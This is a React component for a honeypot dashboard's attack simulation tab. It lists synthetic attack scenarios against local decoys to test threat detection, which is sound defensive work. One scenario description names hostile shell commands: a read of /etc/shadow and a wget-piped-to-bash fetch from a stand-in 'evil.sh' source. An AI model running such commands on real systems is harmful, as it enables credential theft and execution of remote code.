import React, { useState } from 'react';
import {
  Zap,
  Terminal,
  ShieldAlert,
  Play,
  RotateCw,
  Sliders,
  CheckCircle2,
  Clock,
  Layers,
  Activity,
  AlertTriangle,
  Info
} from 'lucide-react';

export default function SimulationLabTab({
  onRunSimulation,
  simulationHistory = [],
  isSimulating = false
}) {
  const [intensity, setIntensity] = useState('medium');
  const [customIp, setCustomIp] = useState('');
  const [activeScenario, setActiveScenario] = useState(null);
  const [lastResult, setLastResult] = useState(null);
  const [consoleLogs, setConsoleLogs] = useState([
    '[*] PHANTOM-X Attack Simulation Lab initialized.',
    '[*] Ready to generate controlled synthetic adversary traffic against local decoys.',
    '[*] Target environment: 127.0.0.1 (Strict local loopback isolation).',
  ]);

  const scenarios = [
    {
      id: 'ssh_bruteforce',
      title: 'SSH Dictionary Brute-Force',
      target: 'SSH Honeypot (Port 2222)',
      protocol: 'SSH-2.0',
      description: 'Simulates rapid credential spray targeting root, admin, support, and ubnt accounts to trigger brute-force detection and honeypot tarpitting.',
      tags: ['T1110.001', 'Credential Spray', 'Brute-Force'],
      color: 'border-cyan-500/40 text-cyan-400 bg-cyan-950/20'
    },
    {
      id: 'port_scan',
      title: 'Port Scanning Reconnaissance',
      target: 'Multiple Decoys (Ports 2222, 2323, 8080, 1883, 3306)',
      protocol: 'TCP SYN / Connect',
      description: 'Simulates fast network reconnaissance scanning across all PHANTOM-X exposed decoy ports to trigger multi-port scan heuristics and attacker profiling.',
      tags: ['T1046', 'Network Discovery', 'SYN Sweep'],
      color: 'border-blue-500/40 text-blue-400 bg-blue-950/20'
    },
    {
      id: 'http_probe',
      title: 'Suspicious Web HTTP Probing',
      target: 'HTTP Honeypot (Port 8080)',
      protocol: 'HTTP/1.1',
      description: 'Sends directory traversal attacks, `.env` file harvesting probes, `/admin/config.php` inquiries, and SQL injection strings against the web admin honeypot.',
      tags: ['T1190', 'Web Probing', 'Path Traversal'],
      color: 'border-amber-500/40 text-amber-400 bg-amber-950/20'
    },
    {
      id: 'iot_mqtt',
      title: 'MQTT IoT Unauthorized Access',
      target: 'IoT Device Honeypot (Port 1883)',
      protocol: 'MQTT 3.1.1',
      description: 'Simulates unauthorized telemetry injection, camera snapshot topic snooping, and actuator override attempts targeting virtualized smart devices.',
      tags: ['T1078', 'IoT Exploitation', 'MQTT Snooping'],
      color: 'border-emerald-500/40 text-emerald-400 bg-emerald-950/20'
    },
    {
      id: 'shell_command',
      title: 'Suspicious Command Execution',
      target: 'SSH Honeypot (Simulated Shell)',
      protocol: 'Interactive Shell',
      description: 'Injects privilege escalation and reverse shell commands (`cat /etc/shadow`, `sudo -l`, `wget evil.sh | bash`) into the simulated shell to test NLP classification.',
      tags: ['T1059.004', 'Privilege Escalation', 'NLP Classifier'],
      color: 'border-purple-500/40 text-purple-400 bg-purple-950/20'
    },
    {
      id: 'db_probe',
      title: 'Fake Database Unauthorized Access',
      target: 'Fake Database Honeypot (Port 3306)',
      protocol: 'MySQL / DB Handshake',
      description: 'Executes unauthorized MySQL login handshakes, `SHOW TABLES` enumeration, and SQL injection probes against synthetic database decoys.',
      tags: ['T1087', 'Database Enumeration', 'SQLi'],
      color: 'border-rose-500/40 text-rose-400 bg-rose-950/20'
    },
  ];

  const handleRun = async (scenarioId) => {
    setActiveScenario(scenarioId);
    const timestamp = new Date().toLocaleTimeString();
    setConsoleLogs((prev) => [
      ...prev,
      `[${timestamp}] [*] Initiating ${scenarioId} simulation (Intensity: ${intensity.toUpperCase()})...`,
    ]);

    try {
      const res = await onRunSimulation(scenarioId, intensity, customIp || null);
      setLastResult(res);
      setConsoleLogs((prev) => [
        ...prev,
        `[${new Date().toLocaleTimeString()}] [+] Simulation completed in ${res.duration_seconds}s.`,
        `[${new Date().toLocaleTimeString()}] [✓] Generated ${res.events_count} synthetic events from ${res.simulated_attacker_ip}.`,
        `[${new Date().toLocaleTimeString()}] [★] AI Threat Detection Engine triggered! Live dashboard updated.`,
      ]);
    } catch (err) {
      setConsoleLogs((prev) => [
        ...prev,
        `[${new Date().toLocaleTimeString()}] [-] Simulation failed: ${err.message}`,
      ]);
    } finally {
      setActiveScenario(null);
    }
  };

  return (
    <div className="space-y-6">
      {/* Header */}
      <div className="flex flex-col md:flex-row md:items-center justify-between pb-4 border-b border-slate-800">
        <div>
          <h1 className="text-xl font-mono font-bold text-slate-100 flex items-center space-x-2">
            <Zap className="w-5 h-5 text-amber-400" />
            <span>ATTACK SIMULATION LAB</span>
          </h1>
          <p className="text-xs text-slate-400 mt-1">
            Controlled laboratory testing environment to validate real-time honeypot capture, AI threat scoring, and adaptive deception rules.
          </p>
        </div>

        {/* Global Controls */}
        <div className="mt-3 md:mt-0 flex flex-wrap items-center gap-3 text-xs">
          {/* Intensity Selector */}
          <div className="flex items-center space-x-1.5 bg-slate-900 border border-slate-800 px-3 py-1.5 rounded-lg">
            <Sliders className="w-3.5 h-3.5 text-slate-400" />
            <span className="text-slate-400">Intensity:</span>
            {['low', 'medium', 'high'].map((lvl) => (
              <button
                key={lvl}
                onClick={() => setIntensity(lvl)}
                className={`px-2 py-0.5 rounded text-[11px] font-mono uppercase transition-colors ${
                  intensity === lvl
                    ? 'bg-amber-500/20 text-amber-300 border border-amber-500/40 font-bold'
                    : 'text-slate-500 hover:text-slate-300'
                }`}
              >
                {lvl}
              </button>
            ))}
          </div>

          {/* Custom IP input */}
          <div className="flex items-center space-x-1.5 bg-slate-900 border border-slate-800 px-3 py-1.5 rounded-lg">
            <span className="text-slate-400 text-[11px] font-mono">Attacker IP:</span>
            <input
              type="text"
              placeholder="Auto-generated"
              value={customIp}
              onChange={(e) => setCustomIp(e.target.value)}
              className="w-28 bg-transparent text-slate-200 text-xs font-mono focus:outline-none placeholder:text-slate-600"
            />
          </div>
        </div>
      </div>

      {/* Safety Notice */}
      <div className="p-3.5 rounded-xl bg-amber-950/30 border border-amber-800/40 flex items-center space-x-3 text-xs text-amber-200">
        <AlertTriangle className="w-5 h-5 text-amber-400 flex-shrink-0" />
        <p>
          <span className="font-bold">Strict Laboratory Isolation:</span> All simulation scenarios generate synthetic packets directed strictly to local honeypot sockets (127.0.0.1). No external IP addresses or third-party networks are ever targeted.
        </p>
      </div>

      {/* Scenarios Grid */}
      <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
        {scenarios.map((sc) => {
          const isCurrentRunning = isSimulating && activeScenario === sc.id;

          return (
            <div
              key={sc.id}
              className={`rounded-xl bg-[#0c1424] border border-slate-800 p-5 flex flex-col justify-between hover:border-slate-700 transition-all shadow-md group ${
                isCurrentRunning ? 'ring-1 ring-amber-400' : ''
              }`}
            >
              <div>
                <div className="flex items-start justify-between mb-3">
                  <span className={`text-[10px] font-mono uppercase px-2 py-0.5 rounded border font-semibold ${sc.color}`}>
                    {sc.protocol}
                  </span>
                  <span className="text-[10px] font-mono text-slate-500">{sc.target}</span>
                </div>

                <h3 className="text-sm font-mono font-bold text-slate-100 group-hover:text-cyan-300 transition-colors">
                  {sc.title}
                </h3>
                <p className="text-xs text-slate-400 mt-2 line-clamp-3 leading-relaxed">
                  {sc.description}
                </p>

                {/* MITRE Tags */}
                <div className="flex flex-wrap gap-1.5 mt-3">
                  {sc.tags.map((t, i) => (
                    <span key={i} className="text-[10px] font-mono px-1.5 py-0.5 rounded bg-slate-900 text-slate-400 border border-slate-800">
                      {t}
                    </span>
                  ))}
                </div>
              </div>

              {/* Action Button */}
              <div className="pt-4 mt-4 border-t border-slate-800/80 flex items-center justify-between">
                <span className="text-[10px] font-mono text-slate-500">
                  {intensity.toUpperCase()} INTENSITY
                </span>

                <button
                  onClick={() => handleRun(sc.id)}
                  disabled={isSimulating}
                  className={`px-3 py-1.5 rounded-lg text-xs font-mono font-medium flex items-center space-x-1.5 transition-all ${
                    isCurrentRunning
                      ? 'bg-amber-600 text-white animate-pulse'
                      : 'bg-slate-800 hover:bg-cyan-600 hover:text-white text-slate-200 border border-slate-700'
                  } disabled:opacity-50`}
                >
                  {isCurrentRunning ? (
                    <>
                      <RotateCw className="w-3.5 h-3.5 animate-spin" />
                      <span>Transmitting...</span>
                    </>
                  ) : (
                    <>
                      <Play className="w-3.5 h-3.5" />
                      <span>Run Simulation</span>
                    </>
                  )}
                </button>
              </div>
            </div>
          );
        })}
      </div>

      {/* Live Lab Terminal Output & Recent Simulation Runs */}
      <div className="grid grid-cols-1 lg:grid-cols-2 gap-5">
        {/* Terminal Log Console */}
        <div className="p-4 rounded-xl bg-[#080d19] border border-slate-800 font-mono text-xs flex flex-col justify-between">
          <div className="flex items-center justify-between pb-2 mb-2 border-b border-slate-800">
            <div className="flex items-center space-x-2">
              <Terminal className="w-4 h-4 text-cyan-400" />
              <span className="text-slate-300 font-bold text-xs">Simulation Terminal Stream</span>
            </div>
            <span className="text-[10px] text-slate-500">Live Socket Traffic</span>
          </div>

          <div className="h-52 overflow-y-auto space-y-1 text-slate-300 p-2 bg-[#050811] rounded border border-slate-900 text-[11px]">
            {consoleLogs.map((log, i) => (
              <div key={i} className="leading-relaxed">
                {log.startsWith('[-]') ? (
                  <span className="text-rose-400">{log}</span>
                ) : log.startsWith('[✓]') || log.startsWith('[★]') ? (
                  <span className="text-emerald-400 font-semibold">{log}</span>
                ) : log.startsWith('[+]') ? (
                  <span className="text-cyan-300">{log}</span>
                ) : (
                  <span className="text-slate-400">{log}</span>
                )}
              </div>
            ))}
          </div>

          <div className="pt-2 text-[10px] text-slate-500 flex justify-between">
            <span>Synthetic traffic injected through local Python socket client.</span>
            <button
              onClick={() => setConsoleLogs(['[*] Terminal cleared. Ready.'])}
              className="text-slate-400 hover:text-slate-200 underline"
            >
              Clear Log
            </button>
          </div>
        </div>

        {/* Previous Simulation History Table */}
        <div className="p-4 rounded-xl bg-[#0c1424] border border-slate-800 flex flex-col justify-between">
          <div className="flex items-center justify-between pb-2 mb-2 border-b border-slate-800">
            <div className="flex items-center space-x-2">
              <Clock className="w-4 h-4 text-amber-400" />
              <span className="text-slate-200 font-bold text-xs font-mono">Simulation Lab History</span>
            </div>
            <span className="text-[10px] font-mono text-slate-400">{simulationHistory.length} Recorded Runs</span>
          </div>

          <div className="h-52 overflow-y-auto">
            <table className="w-full text-left text-xs">
              <thead>
                <tr className="border-b border-slate-800 text-[10px] font-mono uppercase text-slate-500">
                  <th className="py-2 px-2">Time</th>
                  <th className="py-2 px-2">Scenario</th>
                  <th className="py-2 px-2">Events</th>
                  <th className="py-2 px-2">Status</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/60 font-mono text-[11px]">
                {simulationHistory.length > 0 ? (
                  simulationHistory.slice(0, 7).map((sh, idx) => (
                    <tr key={idx} className="hover:bg-slate-900/40">
                      <td className="py-2 px-2 text-slate-400 whitespace-nowrap">
                        {new Date(sh.timestamp).toLocaleTimeString()}
                      </td>
                      <td className="py-2 px-2 text-slate-200 whitespace-nowrap font-medium">
                        {sh.scenario_name}
                      </td>
                      <td className="py-2 px-2 text-cyan-300">
                        {sh.events_generated} events
                      </td>
                      <td className="py-2 px-2">
                        <span className="text-[10px] px-1.5 py-0.5 rounded bg-emerald-950 text-emerald-400 border border-emerald-800">
                          {sh.status}
                        </span>
                      </td>
                    </tr>
                  ))
                ) : (
                  <tr>
                    <td colSpan={4} className="py-8 text-center text-slate-500 text-xs">
                      No simulation runs recorded yet. Execute a scenario above.
                    </td>
                  </tr>
                )}
              </tbody>
            </table>
          </div>

          <div className="pt-2 text-[10px] text-slate-500 font-mono">
            All events generated are labeled with <span className="text-amber-400">is_simulated=True</span> in the database.
          </div>
        </div>
      </div>
    </div>
  );
}
